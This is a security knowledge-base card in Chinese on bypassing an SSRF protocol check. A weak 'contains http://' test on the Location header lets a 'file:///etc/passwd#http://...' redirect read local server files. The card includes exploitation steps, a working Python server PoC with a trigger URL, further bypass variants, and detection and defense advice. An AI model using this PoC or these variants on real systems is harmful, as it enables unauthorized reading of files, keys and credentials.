---
id: web-generic-ssrf-location-contains-http-file-scheme-fragment-file-read
title: SSRF 重定向协议校验绕过：Location 仅检查包含 http://，file:///etc/passwd#http://... 以 file 协议读取本地文件
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-location-contains-http-scheme-fragment-file-read
tags:
- ssrf
- redirect
- location
- file-scheme
- filter-bypass
- java
- file-read
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1215
  verified_at: '2026-12-14T05:07:33+08:00'
  notes: 已对照原文全文与 10 张图核对：图07 显示 url 指向攻击者服务器后经 Location 为 file 协议加 fragment 内 http 的构造读出 passwd；getUrl 的 http 前缀校验与禁止跳转、Location 仅包含 http 子串检查、Python 恶意 HTTP 服务器 PoC 均与原文一致。无日号与作者包名。未执行 PoC。
url: /docs/web/generic/ssrf/web-generic-ssrf-location-contains-http-file-scheme-fragment-file-read/
draft: false
kb_aliases:
- Location 头 SSRF
- 重定向协议白名单绕过
- file 协议片段绕过
- contains http 检查绕过
- 服务端跟随 Location 读文件
- file:///etc/passwd#http://
---

## 一句话结论

SSRF 端点先校验用户提交的 URL 以 `http` 开头、本身不跟随跳转，但随后会读取响应中的 `Location` 头并自行发起第二次请求，且对 `Location` 只检查「是否包含 `http://`」；攻击者控制服务器返回 `Location: file:///etc/passwd#http://www.baidu.com`，子串检查通过而实际协议是 `file:`，服务端以文件协议读取本地文件并把内容回显。

## 原理

- **两段式请求**：`getUrl()` 先校验用户 URL：必须 `http` 开头、是有效外部 URL，并显式禁止自动跟随重定向（`setInstanceFollowRedirects(false)`）；校验只针对初始 URL。之后应用读取响应状态/`Location` 头，并按 `Location` 自行发起第二次请求。
- **弱校验**：对 `Location` 的值只做 `contains("http://")` 一类子串检查，而不是解析 URL 后比较 `protocol`。`file:///etc/passwd#http://www.baidu.com` 中 `#` 之后是 fragment，`http://` 子串存在使检查通过；URL 解析器取到的协议仍是 `file:`。
- **file 协议读取**：Java `URL`/`URLConnection` 对 `file:` 打开本地文件流，服务端把读取内容写回响应；于是 SSRF 从「访问外部 HTTP」变成「读取服务器本地任意文件」。
- **为什么成立**：安全决策依赖字符串包含而非协议解析，且第二跳请求没有重新做协议/地址校验；fragment 在 URL 语义中不参与资源定位，恰好用来“藏”通过检查的子串。

## 触发条件

- SSRF 端点允许用户提交 URL，校验初始 URL 以 http 开头；禁止自动跟随但应用手动跟随 `Location`。
- `Location` 校验为子串/正则包含 `http://`（或类似弱检查），未解析协议白名单。
- 底层客户端支持 `file:` 等非 HTTP 协议（`URLConnection`、部分 curl 用法等）。
- 响应内容会被回显/写回给攻击者（直接读取文件内容）或至少可判断存在性。

## 利用步骤

1. 确认 SSRF 参数（如 `?url=`）可访问外部 HTTP，且直接提交 `file:///etc/passwd` 会被初始 http 前缀校验拦截。
2. 在攻击者服务器上实现一个 HTTP 服务：无论请求路径如何，都返回 `HTTP/1.1 200 OK` 与 `Location: file:///etc/passwd#http://www.baidu.com`（可替换为其他敏感文件路径）。
3. 向目标提交 `?url=http://<攻击者服务器>:8888/`：第一跳通过 http 校验；应用读取 `Location` 并做包含检查，`#` 后的 `http://` 令其通过。
4. 应用按 `Location` 发起第二跳，`file:` 协议读取本地文件，内容被写回响应；浏览器中即可看到 `/etc/passwd`。
5. 按需替换路径读取配置、密钥、源码；结合其他漏洞继续利用。

## PoC

```python
import socket
from multiprocessing import Process

def handle_client(client_socket):
    request_data = client_socket.recv(1024)
    response_start_line = "HTTP/1.1 200 OK\r\n"
    # 包含 http:// 子串通过弱检查，实际协议是 file:
    response_headers = "Location:file:///etc/passwd#http://www.baidu.com"
    response_body = "<h1>Python HTTP Test</h1>"
    response = response_start_line + response_headers + "\r\n" + response_body
    client_socket.send(bytes(response, "utf-8"))
    client_socket.close()

if __name__ == "__main__":
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.bind(("", 8888))
    server_socket.listen(128)
    while True:
        client_socket, client_address = server_socket.accept()
        p = Process(target=handle_client, args=(client_socket,))
        p.start()
        client_socket.close()
```

```text
# 触发 SSRF：第一跳访问攻击者服务器，第二跳按 Location 以 file: 读取本地文件
http://target:8080/<应用路径>?url=http://<攻击者服务器IP>:8888/
# 响应体为 /etc/passwd 内容（root:*:0:0:...）
```

说明：原文截图显示响应页面直接渲染了目标机 `/etc/passwd`；未在本环境复跑。

## 变体与关联

- **与 302 内网绕过卡的区别**：[[web-generic-ssrf-private-ip-check-302-redirect-localhost-trust]] 绕过的是初始 host 的私有 IP 校验、第二跳仍是 http 访问内网路由；本卡绕过的是 `Location` 的协议子串校验、第二跳改用 `file:` 读本地文件。
- **协议/地址绕过变体**：`file:` 换 `jar:`、`ftp:`、`gopher:`（视客户端支持）；用 `@`、反斜杠、大小写、双写 scheme（`hthttp://tp://`）、`%00` 截断等变形尝试其他白名单；fragment 藏子串的手法也适用于检查 `http` 出现在路径/查询中的场景。
- **关联**：[[web-generic-url-backslash-authority-whitelist-bypass-postmessage-leak]]（URL 解析差异类白名单绕过）、[[web-generic-ssrf-mip-cms-admin-urlpost-postaddress-curl-file-read]]（curl 系 file 读取）。
- **边界**：若应用解析 URL 后严格比较 `protocol` 为 http/https、或第二跳使用仅支持 HTTP 的客户端、或禁止跨协议重定向，本链失败。

## 检测与防御

- **代码层**：解析 `Location` 为 `URL`/`URI` 对象后校验 `protocol` 只允许 `http:`/`https:`，再校验解析出的主机地址非内网；不要用字符串包含判断协议。
- **网络层**：SSRF 客户端禁止 `file:`/`jar:`/`ftp:`/`gopher:` 等协议；限制出网与内网访问，必要时经统一代理逐跳校验。
- **检测**：SSRF 请求参数指向的外部服务返回的 `Location` 含非 http(s) 协议或 `#` 后拼接 `http://` 的异常结构；响应体出现 `/etc/passwd`、`root:x:0:0`、私钥等特征；同一 URL 参数触发的第二跳目标协议与首跳不一致。
